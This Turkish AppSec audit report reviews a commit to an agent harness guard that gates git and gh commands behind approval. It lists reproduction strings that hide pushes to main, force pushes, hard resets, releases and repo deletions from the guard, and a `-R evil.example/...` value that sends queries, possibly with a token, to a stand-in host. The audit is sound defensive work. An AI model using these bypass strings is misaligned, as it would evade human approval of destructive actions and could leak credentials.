51baafaa1f9dd22ecb677beac4ff341d3a0b7cb3
Karar: CRITICAL ve HIGH yok, ama MEDIUM S-37 açık. Bu commit bu hâliyle teslim edilmemeli; düzeltme turu gerekir.

AppSec raporu: spec 0032 delta | Durak: B (kod), yeni imzadan sonra 1. tur | Taban: b515d20
Özet: CRITICAL 0 · HIGH 0 · MEDIUM 1 · LOW 4 · INFO 1
Açık bulgu: 6 (S-37 ile S-42). S-36 bilinen açık listesindedir, burada sayılmadı.

Yöntem: İki sürüm ayrı klasöre çıkarıldı ve aynı hook girdisiyle, deneme depolarında karşılaştırıldı. İncelenen komutların hiçbiri çalıştırılmadı. "Sessiz", guard'ın görüş bildirmemesidir. ⏎ satır sonudur. Sonuç sırası: b515d20 -> 51baafa.

## Sorulara kısa cevap
1. S-33, S-34 ve S-35'in yazılı bütün vakaları kapandı. Aynı sınıftan dar biçimler açık (S-42). A-3, `-R` ayrı bir sözcükken her yerde kapalı; birleşik kısa seçenekte açık (S-40).
2. Gerileme var: S-37, S-38, S-39.
3. Seçenek enjeksiyonu yok. Sorgu, komut metninin seçtiği sunucuya CEO cevap vermeden gider (S-41).
4. Guard'ın okuma süresinde patlama yok. `-R` ile gereken `gh` sorgusu sayısı artabiliyor (S-41).
5. Bozuk girdide yeni bir açık kapı yok.

## Bulgular

### S-37 [MEDIUM] Gerileme: `${...}` içindeki tek `{` sonraki komutları gizliyor
- Yer: `harness/guard.js:506-515` (`bd` sayacı, `:514`).
- Neden: Olağan okuma artık `${...}` içindeki süslü parantezleri iç içe sayıyor. Bash öyle yapmaz; `${X:-{}` ilk `}` ile biter (bash'te `echo` ile doğrulandı). Guard sonraki `}` karakterine ya da metnin sonuna kadar her şeyi tek sözcük sayıyor.
- Spec'ten sapma: §7.4'teki "braces nest" cümlesi yalnız eklenen okumayı anlatır ve "This reading only adds asks" der. Kod bunu olağan okumaya da uyguladı.
- Tekrar üretme (`feat/x` dalında, `auto` ve `default`). Hepsi ask -> sessiz; ilk imzadan önceki tabanda da ask:
  - `{ B=${BODY:-{\}}; git push origin main; }`
  - `rel() {⏎  local b=${1:-{\}}⏎  git push origin main⏎}⏎rel`
  - `B=${BODY:-{\}}⏎git -C "$(git rev-parse --show-toplevel)" push origin main`, aynısı `reset --hard` ile
  - `B=${BODY:-{\}}⏎git -C "/x/my app" push origin main`
  - `{ N=${L%%{*}; git push origin main; }`
  - `{ N=${L##*{}; git push --force origin feat/x; }`, aynısı `git reset --hard HEAD~1` ve `gh api -X DELETE repos/o/r` ile
  - `{ N=${L%%{*}; gh release create v1; }`
- Etkilenmeyenler: `${BODY:-{}}`, `${A:-{a,b}}`, `${B:-'{}'}`; ayrıca `B=${BODY:-{\}}⏎git push origin main` (arkasında `}` yok ve klasör adı düz).
- Derece: Etki, sorulmadan `main`'e push, zorla push, sert reset ya da sürüm yayınıdır. `${X:-{\}}`, bash'te boş JSON varsayılanının olağan yazımıdır; yanında yalnız bir fonksiyon, grup ya da `-C "$(...)"` yeter. S-30 ile aynı derece.
- Düzeltme: `:514` yalnız `ext` okumasında saysın (`c === "{" && ext`). Olağan okuma b515d20'deki hâline döner. Bu, imzalı metne uymaktır. Yukarıdaki satırlar `guard.sh`'a eklenmeli. Düzeltme denenmedi.

### S-38 [LOW] Gerileme: `((` aralığı ham metinden hesaplanıyor
- Yer: `harness/guard.js:479-485`, `:599`.
- Neden: Tırnak, yorum ya da heredoc gövdesindeki bir `((` de aralık açıyor. Kapanmazsa sonraki bütün heredoc'lar açılmıyor ve gövdeleri komut olarak okunuyor.
- Gizleme, ask -> sessiz (ilk tabanda da sessiz):
  - `grep '((' f; cat > n <<\EOF⏎it's⏎EOF⏎git push origin main # don't`
  - `echo '((' ; cat <<\EOF⏎it's⏎EOF⏎git push origin main⏎echo 'x`
  - `# ((⏎cat <<'E F'⏎echo "⏎E F⏎git push origin main⏎echo "x`
  - Dört koşul birlikte gerekir: başıboş `((`, `\EOF` ya da boşluklu bir bitiş sözcüğü, gövdede tek tırnak, sonrasında ikinci bir tek tırnak. `<<'EOF'` ve `<<EOF` ile üretilemedi.
- Yanlış soru, sessiz -> ask:
  - `grep '((' f⏎git commit -F - <<'EOF'⏎...git push origin main...⏎EOF⏎git push origin feat/x`
  - ilk heredoc'un gövdesinde `f((x)=>{`, ikincisinin gövdesinde `git push origin main` satırı
- Canlı örnek: İnceleme sırasında yalnız dosya yazan çok heredoc'lu bir komut "CI henüz sonuç bildirmedi" diye reddedildi. Metinde `((` ve bir PR birleştirme satırı vardı. Büyük olasılıkla neden budur; o komut iki sürümde ayrıca denenmedi.
- Düzeltme: Aralığı ham metinden değil, okuyucunun kendisinden çıkarın: `list` içinde bitişik `((` görülünce derinliği hatırlayın. Tırnak, yorum ve heredoc gövdesi o noktada zaten ayrılmıştır. Denenmedi.

### S-39 [LOW] Gerileme: kırmızı CI'da ret, yalnız soruya dönüyor
- Yer: `harness/guard.js:1013-1015`.
- Tekrar üretme (bir kontrol kırmızı), deny -> ask: `gh pr merge 5 --repo=`, `gh pr merge 5 -R ''`, `gh pr merge 5 -R`, `gh pr merge 5 -R "$X"`, `gh pr merge 5 -t -R`.
- Eksik ve çalışma anında oluşan değer için "sorgu yok, sor" imzalı metindir (§7.4), ama REQ-15 ile ("en az seçeneksiz hâli kadar sıkı") çelişir. Boş değeri spec adlandırmıyor. `gh` boş değerde büyük olasılıkla bulunduğu depoyu kullanır (doğrulanmadı).
- Derece: CEO yine de soruluyor.
- Düzeltme: Boş değerde sorgu `--repo` olmadan yapılsın; folds satırı yeter. Öteki iki hâl imzalı metindir: kalan risk olarak kabul ya da ayrı hızlı spec.

### S-40 [LOW] Aynı sınıf açık kaldı: birleşik kısa seçenekte `-R`
- Yer: `harness/guard.js:1001-1005` (yalnız `-R` ile başlayan sözcük tanınıyor).
- Tekrar üretme, sessiz -> sessiz (taban dal `test`, kontroller yeşil):
  - `gh pr merge 5 -sR o/r`, `-dR o/r`, `-sdRo/r`; `gh pr merge -sR o/r 5`
  - `gh pr -dRo/r merge 5`, `gh pr -sdRo/r merge 5`: kontroller kırmızıyken de sessiz
- `gh` 2.105.0 `pr -dRo/r merge --help` biçimini kabul ediyor (yalnız yardım metni okundu).
- İlk gruptaki sorgu yanlış depoya gider: yerel PR 5 yeşilse `o/r` deposundaki PR 5 sorulmadan birleşir. Spec §7.4: "`gh pr merge` with the option always asks".
- Ek: `-R=o/r` sorar, ama sorgu `--repo==o/r` ile gider; adı verilen deponun kırmızı CI'ı görülmez.
- Düzeltme: Tek çizgili sözcükte `R` harfini küme içinde de arayın (`/^-[a-zA-Z]*R/`), değer başındaki `=` işaretini atın. Fazla eşleşme yalnız fazladan soru üretir.

### S-41 [LOW] Yeni: `-R` değeri, CEO cevap vermeden sorgunun gideceği sunucuyu seçiyor
- Yer: `harness/guard.js:27`, `:37`, `:1019` ve sonrası.
- Kanıt (sahte `gh`): `gh pr merge 5 -R evil.example/o/r` iki çağrı üretir: `pr view 5 --repo=evil.example/o/r`. b515d20'de ikisi de `pr view 5` idi.
- `gh help environment`: `GH_ENTERPRISE_TOKEN`, `github.com` ve `ghe.com` dışındaki her sunucu için kullanılır. Ortamda bu değişken varsa belgeye göre anahtar, metindeki sunucuya gider. `GH_TOKEN` yalnız `github.com`, `ghe.com` alt alanları ve `github.localhost` içindir. Hiçbir sunucuya bağlanılmadı; anahtarsız durumda ne gönderildiği doğrulanmadı.
- Daha eski yol: PR numarası yerine tam URL verilirse `gh` aynı şeyi önceden de yapıyordu (koddan okundu).
- Süre: Cevap vermeyen `gh` ile `gh pr merge 5 -R h/a/1; gh pr merge 5 -R h/a/2` 30 sn -> 60 sn. İki ayrı PR numarası b515d20'de de 60 sn sürüyordu. Hook ayarında süre sınırı yok; sunucunun varsayılan sınırında ne olduğu doğrulanmadı.
- Seçenek enjeksiyonu yok: değer tek argümandır ve kabuk kullanılmaz. `-R --web` -> `--repo=--web`; `-R 'o/r --web'` -> tek argüman.
- Düzeltme: Yalnız `OWNER/REPO` ya da `github.com/OWNER/REPO` biçiminde sorgu yapın; başka değerde sorgusuz sorun. `gh` sorgularına da tek bir toplam süre verin. İmzalı metin her okunabilir değer için sorgu istediğinden bu iş ayrı hızlı spec'e uygundur.

### S-42 [INFO] Aynı sınıftan, iki sürümde de sessiz kalan dar biçimler
- `bash -c 'cd a&git -C "/x/R&D" push origin main'` ve `${D:-a b}` ile aynısı: bitişik `&` bir okumada komutu, ötekinde klasörü böler.
- `bash -c` içinde klasör adında `&&`, `;`, `|`, `(`, boşluk ya da boşluklu `&`: O-5 sınıfı.
- `bash -c 'gh -R "$(gh repo view --json nameWithOwner -q .nameWithOwner)" release create v1'` ve `pr merge` ile aynısı: O-5'in `gh` karşılığı, açık listesinde adı yok.
- `gh pr -t x merge 5`, `gh pr --squash=true merge 5`: alt komuttan önce `-R` dışında seçenek. `gh` ikisini de kabul ediyor. Daha eski açık.
- `let N=1<<4⏎git push origin main⏎cat > f <<E⏎4⏎E`: `(( ))` dışındaki kaydırma. Daha eski açık.
- Öneri: README G-42'ye ve sonraki hızlı spec'in listesine ekleyin.

## Sınıflandırma
| Sınıf | Bulgular |
|---|---|
| Bu deltanın getirdiği gerileme | S-37, S-38, S-39 |
| Bu deltanın getirdiği yeni davranış | S-41 |
| Aynı sınıf, açık kaldı | S-40, S-42 (ilk üç madde) |
| Daha eski açık | S-42 (son iki madde) |

## Karşılaştırma kümeleri (b515d20 -> 51baafa)
| Küme | Vaka | Gevşeyen | Sıkılaşan |
|---|---|---|---|
| `guard.sh` metninden çıkarılan dizgiler, kontroller yeşil, `feat/x`, default | 2.100 | 0 | 38 |
| Aynı kümeden git/gh içerenler, bir kontrol kırmızı, `main`, auto | 646 | 3 (S-39) | 33 |
| Rastgele karışım | 2.500 | 20, hepsinde `${BODY:-{\}}` var (S-37) | 49 |
| Rastgele karışım, o parça çıkarılmış | 4.000 | 0 | 92 |

`guard.sh` dizgileri metinden çıkarıldı; testin kendi depoları ve sahte araçları kurulmadı. Push metinlerinin FAIL ve ADDRESS ayrımı koddan okundu: soran durumlar kümesi değişmemiş.

## Süre ve bozuk girdi
- `((` x 20.000, `((a))` x 10.000, `{` x 50.000, `${a:-{` x 3.000, `bash -c` içinde `a&b` x 10.000, `$({` x 1.000, 12 kat iç içe `eval`: iki sürüm en çok birkaç ms ayrılıyor, hepsi 0,1 sn altında.
- 3.000 satır `x <<4`: 0,42 -> 0,46 sn (S-36, değişmedi). Açık bir `((` varken 0,40 -> 0,21 sn.
- Boş ya da bozuk JSON ve aşırı iç içelik: ret. `bash -c` içinde 100.000 `${`: sessiz -> ret.
- JSON dizi ya da sayı olan girdi ve metin olmayan `command`: iki sürümde de sessiz. Daha eski; araç böyle girdi üretmez.

## Kapsam ve gizlilik
- Delta: `harness/guard.js`, `harness/README.md`, `harness/test/guard.sh`, spec dosyası ve iki yeni kanıt dosyası. `harness/test` içinde silinen satır yok.
- Eklenen satırlarda anahtar biçimi ya da ev dizini yolu bulunmadı.
- Yukarıda anılan reddi verirken canlı guard'ın kendisi büyük olasılıkla bir `gh pr view` okuması yaptı. Bu birim ağ çağrısı yapan bir komut çalıştırmadı.

## Bakılmayanlar
- `guard.sh`, `policy.sh`, `run.sh` ve `check` tam koşuları (QA'nın işi).
- Önerilen düzeltmeler: hiçbiri denenmedi. Guard, deneme klasöründe bile `harness/guard.js` adlı dosya yazmaya izin vermedi; etrafından dolaşılmadı.
- `gh`'nin gerçek sunucuyla davranışı, boş `--repo=` değeri, hook süre sınırı aşılınca ne olduğu, Linux, zsh'de süslü parantez okuması.
- Bağımlılık ve dinamik tarama: yapılmadı; delta bağımlılık eklemiyor.

## Öneri
1. S-37, S-38, S-40 ve S-39'un boş değer kısmı tek düzeltme turunda kapatılsın. Hiçbiri imzalı metni değiştirmez.
2. S-41 ve S-42 ile S-39'un kalanı ayrı hızlı spec'e ya da kalan riske yazılsın.
3. `harness/` değiştiği için açık ya da kabul edilmiş LOW ve INFO da sayılır; `main` birleştirmesi CEO'ya gider.

Accepted: yok.

S-33, S-34 ve S-35 kapandı; sıkılaştırma satırları:

Fold: S-37 — docs/kanit/0032-appsec-r3.md — `${...}` içinde süslü parantez yalnız eklenen okumada iç içe sayılır; S-37 satırları `guard.sh`'ta iki modda sorar — AC-9, §7.4 "Reading the words"
Fold: S-38 — docs/kanit/0032-appsec-r3.md — tırnak, yorum ve heredoc gövdesindeki `((` aralık açmaz; üç gizleme satırı sorar, iki yanlış soru satırı sessizdir — AC-9, §7.4 "Reading the words"
Fold: S-39 — docs/kanit/0032-appsec-r3.md — `-R`/`--repo` boş değerle gelirse sorgu seçeneksiz yapılır, kırmızı CI reddedilir — AC-12, §7.4 "gh with -R"
Fold: S-40 — docs/kanit/0032-appsec-r3.md — birleşik kısa seçenekteki `R` (`-sR o/r`, `-dRo/r`) ve `-R=o/r` de `-R` sayılır — AC-9, AC-12, §7.4 "gh with -R"
